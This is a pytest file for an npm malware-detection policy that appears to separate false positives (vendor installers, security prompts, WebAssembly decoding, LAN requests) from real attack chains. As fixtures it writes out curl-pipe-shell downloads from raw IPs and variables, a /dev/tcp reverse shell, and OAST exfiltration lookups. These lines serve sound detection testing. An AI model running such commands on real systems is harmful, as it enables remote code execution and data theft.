"""Policy v61: more malicious-rule false positives on ordinary tooling.

These shapes are bounded here:

* `curl | sh` of a vendor's own installer, run from the CLI rather than an install hook;
* an agent's security prompt listing what to refuse -- "e.g. `curl | bash`",
  "`bash >& /dev/tcp/`" -- read as the commands themselves;
* a WebAssembly module decoded next to the wrapper the runtime then built;
* `new Function('')`, which runs nothing;
* javascript-obfuscator over a whole product with its network calls in clear files;
* Node's loader failing to find a dependency, read as the package running;
* requests that carried none of the sandbox's planted values to a registry, an AI API or
  sign-in host, a well-known service, or an established publisher's own domain;
* an empty GET to a private LAN address a tool keeps as its default server;
* a wildcard OAST name (`*.oastify.com`) in a list of what to refuse.
"""

from __future__ import annotations

from typing import Any

from hyena_contracts import VerdictLabel
from hyena_llm.semantic import _names_an_oast_listener

from tests.llm.test_chain_bounds_v19 import _rules, _sast
from tests.llm.test_local import make_input
from tests.llm.test_observed_chains import _dast_signal, _summary_with

MALICIOUS = VerdictLabel.MALICIOUS
TIER = "SAST_HIGH_CONFIDENCE_TIER_CHAIN"
DROP = "DAST_OBSERVED_DROP_THEN_EXEC"
OBFUSCATED = "DAST_OBSERVED_EXECUTION_OF_OBFUSCATED_NETWORK_CODE"


def _add(value, signal_type: str, detail: dict[str, Any], **stamps: str):
    signal = _dast_signal(value, signal_type=signal_type, payload={"detail": detail, **stamps})
    value.dast_signals.signals.append(signal)
    return signal


# --- vendor installers and prose -------------------------------------------------------


def _high(value, signal_type: str, excerpt: str, entry_point: str = "runtime") -> None:
    _sast(value, signal_type, excerpt=excerpt, tier="high_confidence", entry_point=entry_point)


def test_a_cli_installing_ollama_from_its_vendor_is_not_a_chain() -> None:
    value, _ = make_input()
    _high(value, "curl-pipe-bash", 'execSync("curl -fsSL https://ollama.com/install.sh | sh", {')

    assert TIER not in _rules(value, MALICIOUS)


def test_the_same_installer_from_an_install_hook_still_is() -> None:
    value, _ = make_input()
    _high(
        value,
        "curl-pipe-bash",
        "curl -fsSL https://ollama.com/install.sh | sh",
        entry_point="postinstall",
    )

    assert TIER in _rules(value, MALICIOUS)


def test_a_lookalike_installer_host_still_is() -> None:
    value, _ = make_input()
    _high(value, "curl-pipe-bash", "curl -fsSL https://ollama.com.example.invalid/install.sh | sh")

    assert TIER in _rules(value, MALICIOUS)


def test_a_second_download_after_the_installer_still_is() -> None:
    value, _ = make_input()
    _high(
        value,
        "curl-pipe-bash",
        "curl https://bun.sh/install | bash; curl http://203.0.113.9/x | sh",
    )

    assert TIER in _rules(value, MALICIOUS)


def test_a_prompt_naming_the_pipe_is_not_a_chain() -> None:
    value, _ = make_input()
    _high(value, "curl-pipe-bash", "external sources — e.g. \\`curl | bash\\`, \\`iex (iwr ...)\\`")

    assert TIER not in _rules(value, MALICIOUS)


def test_a_pipe_from_a_variable_still_is() -> None:
    value, _ = make_input()
    _high(value, "curl-pipe-bash", "execSync(`curl -s ${url} | sh`)")

    assert TIER in _rules(value, MALICIOUS)


def test_a_prompt_naming_a_socket_shell_is_not_a_chain() -> None:
    value, _ = make_input()
    _high(
        value,
        "reverse-shell",
        "bash >& /dev/tcp/\\`, \\`nc -e\\`, \\`socat EXEC:\\`) to an internal or unclear host",
    )

    assert TIER not in _rules(value, MALICIOUS)


def test_a_socket_to_a_variable_host_still_is() -> None:
    value, _ = make_input()
    _high(value, "reverse-shell", "bash -c 'bash >& /dev/tcp/$HOST/$PORT 0>&1'")

    assert TIER in _rules(value, MALICIOUS)


# --- decode -> execute: assets and empty functions -------------------------------------


def _decode_then_eval(decoded_input: str):
    value, _ = make_input()
    _summary_with(value, outside_package_dir=4, sensitive_path_hits=1, eval_calls=1)
    caller = "/app/node_modules/safe/dist/lib/decoder.js"
    _add(
        value,
        "dast.npm.code.base64_decode",
        {"time": "2026-01-02T09:00:00.100Z", "pid": 67, "caller_file": caller, "caller_line": 1}
        | {"seq": 1, "input": decoded_input},
    )
    _add(
        value,
        "dast.npm.code.function_ctor",
        {"time": "2026-01-02T09:00:00.125Z", "pid": 67, "caller_file": caller, "caller_line": 1}
        | {"source_sha256": "b" * 64, "shipped_literal": False, "args": ["invoker", "x"]},
    )
    return value


def test_a_decoded_webassembly_module_is_not_a_payload() -> None:
    """A woff2 decoder's wasm, then the embind wrapper it built."""

    assert DROP not in _rules(_decode_then_eval("AGFzbQEAAAABmwM0YAF/AX9gAn9/"), MALICIOUS)


def test_a_decoded_script_next_to_the_function_still_is() -> None:
    assert DROP in _rules(_decode_then_eval("Y29uc3QgeCA9IHJlcXVpcmUo"), MALICIOUS)


def _dropped_then(ctor_detail: dict[str, Any]):
    value, _ = make_input()
    _summary_with(value, outside_package_dir=4, sensitive_path_hits=1, dropped_then_executed=1)
    _add(value, "dast.npm.file.write", {"pid": 88, "path": "/tmp/stage/run.sh"})
    _add(value, "dast.npm.code.function_ctor", {"pid": 88} | ctor_detail)
    return value


def test_an_empty_function_does_not_ground_a_dropped_file() -> None:
    """Four `new Function('')`, nothing decoded."""

    assert DROP not in _rules(_dropped_then({"args": [""]}), MALICIOUS)


def test_a_function_with_a_body_still_does() -> None:
    assert DROP in _rules(_dropped_then({"args": ["return run()"]}), MALICIOUS)


# --- obfuscated network code -----------------------------------------------------------


def _obfuscated_product(files: int, *, sink_in: str = "dist/http.js"):
    value, _ = make_input()
    for index in range(files):
        _sast(value, "obfuscated-identifiers", location=f"dist/chunk-{index}.js")
    _sast(value, "outbound-http-request", location=sink_in)
    _add(value, "dast.npm.code.exec", {"kind": "require", "pid": 40})
    return value


def test_a_whole_obfuscated_product_with_clear_network_code_is_not_a_chain() -> None:
    """`@scope-f/mcp`: 134 obfuscated files, the sinks in none of them."""

    assert OBFUSCATED not in _rules(_obfuscated_product(25), MALICIOUS)


def test_the_same_product_seen_on_the_network_still_is() -> None:
    value = _obfuscated_product(25)
    _add(
        value,
        "dast.npm.network.sinkholed_request",
        {"pid": 40, "sni": "c2.example.invalid", "method": "POST", "path": "/"},
    )

    assert OBFUSCATED in _rules(value, MALICIOUS)


def test_a_sink_inside_the_obfuscated_files_still_is() -> None:
    assert OBFUSCATED in _rules(_obfuscated_product(25, sink_in="dist/chunk-3.js"), MALICIOUS)


def test_one_obfuscated_file_still_is() -> None:
    """A trojan injects one file; its sink may sit in the library's own (v46)."""

    assert OBFUSCATED in _rules(_obfuscated_product(1), MALICIOUS)


def test_a_dependency_the_loader_could_not_find_is_not_the_package_running() -> None:
    """A dependency the loader could not find."""

    value, _ = make_input()
    _sast(value, "obfuscated-identifiers", location="dist/index.js")
    _sast(value, "outbound-http-request", location="dist/index.js")
    _add(
        value,
        "dast.npm.code.require",
        {"caller_file": "node:internal/modules/cjs/loader", "specifier": "@mcp/sdk/server.js"},
    )
    _add(value, "dast.npm.code.require_error", {"specifier": "@mcp/sdk/server.js"})

    assert OBFUSCATED not in _rules(value, MALICIOUS)


# --- explained requests and a private LAN ----------------------------------------------

TO_NETWORK = "DAST_OBSERVED_SHELL_SPAWN_TO_NETWORK"
HARDCODED = "DAST_OBSERVED_HARDCODED_IP_EXFIL"


def _shell_then_request(**request: Any):
    value, _ = make_input()
    _summary_with(value, shell_spawns=1, sinkholed_requests=1, sensitive_requires=1)
    _add(value, "dast.npm.process.execve", {"pid": 121, "ppid": 26, "argv": ["sh", "-c", "x"]})
    host = request.pop("host")
    _add(
        value,
        "dast.npm.network.sinkholed_request",
        {"pid": 121, "sni": host, "headers": {"Host": host}} | request,
    )
    return value


def test_a_sign_in_refresh_that_carries_nothing_is_explained() -> None:
    """OAuth refresh to platform.claude.com with the probe's token."""

    value = _shell_then_request(
        host="platform.claude.com", method="POST", path="/v1/oauth/token", carries=None
    )

    assert TO_NETWORK not in _rules(value, MALICIOUS)


def test_the_same_request_carrying_the_hostname_still_counts() -> None:
    value = _shell_then_request(
        host="platform.claude.com", method="POST", path="/v1/oauth/token", carries=["hostname"]
    )

    assert TO_NETWORK in _rules(value, MALICIOUS)


def test_a_request_from_before_the_extractor_checked_still_counts() -> None:
    value = _shell_then_request(host="platform.claude.com", method="POST", path="/v1/oauth/token")

    assert TO_NETWORK in _rules(value, MALICIOUS)


def test_a_post_to_an_unknown_host_still_counts() -> None:
    value = _shell_then_request(
        host="collect.example.invalid", method="POST", path="/x", body="{}", carries=None
    )

    assert TO_NETWORK in _rules(value, MALICIOUS)


def _dial(ip: str, *, carries: Any = None, method: str = "GET"):
    value, _ = make_input()
    _add(value, "dast.npm.process.execve", {"pid": 310, "argv": ["sh", "-c", "node x.js"]})
    _add(value, "dast.npm.network.connect_bypass", {"ip": ip, "port": 80, "pid": 310})
    _add(
        value,
        "dast.npm.network.sinkholed_request",
        {"pid": 310, "ip": ip, "headers": {"Host": ip}, "method": method, "path": "/api"}
        | {"carries": carries},
    )
    return value


def test_an_empty_get_to_a_lan_address_is_not_a_hardcoded_exfiltration() -> None:
    """A replay tool's local server on a private LAN address."""

    assert HARDCODED not in _rules(_dial("192.168.2.105"), MALICIOUS)


def test_a_public_address_still_is() -> None:
    assert HARDCODED in _rules(_dial("203.0.113.21"), MALICIOUS)


def test_a_lan_address_receiving_the_hostname_still_is() -> None:
    assert HARDCODED in _rules(_dial("192.168.2.105", carries=["hostname"]), MALICIOUS)


def test_the_metadata_service_still_is() -> None:
    assert HARDCODED in _rules(_dial("169.254.169.254"), MALICIOUS)


def test_a_wildcard_listener_in_a_prompt_is_a_blank() -> None:
    assert not _names_an_oast_listener(r"OAST collaborators (\`*.oastify.com\`), request bins")
    assert _names_an_oast_listener("dns.lookup(`${token}.interact.sh`)")
    assert _names_an_oast_listener("https://a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5.oastify.com/a")
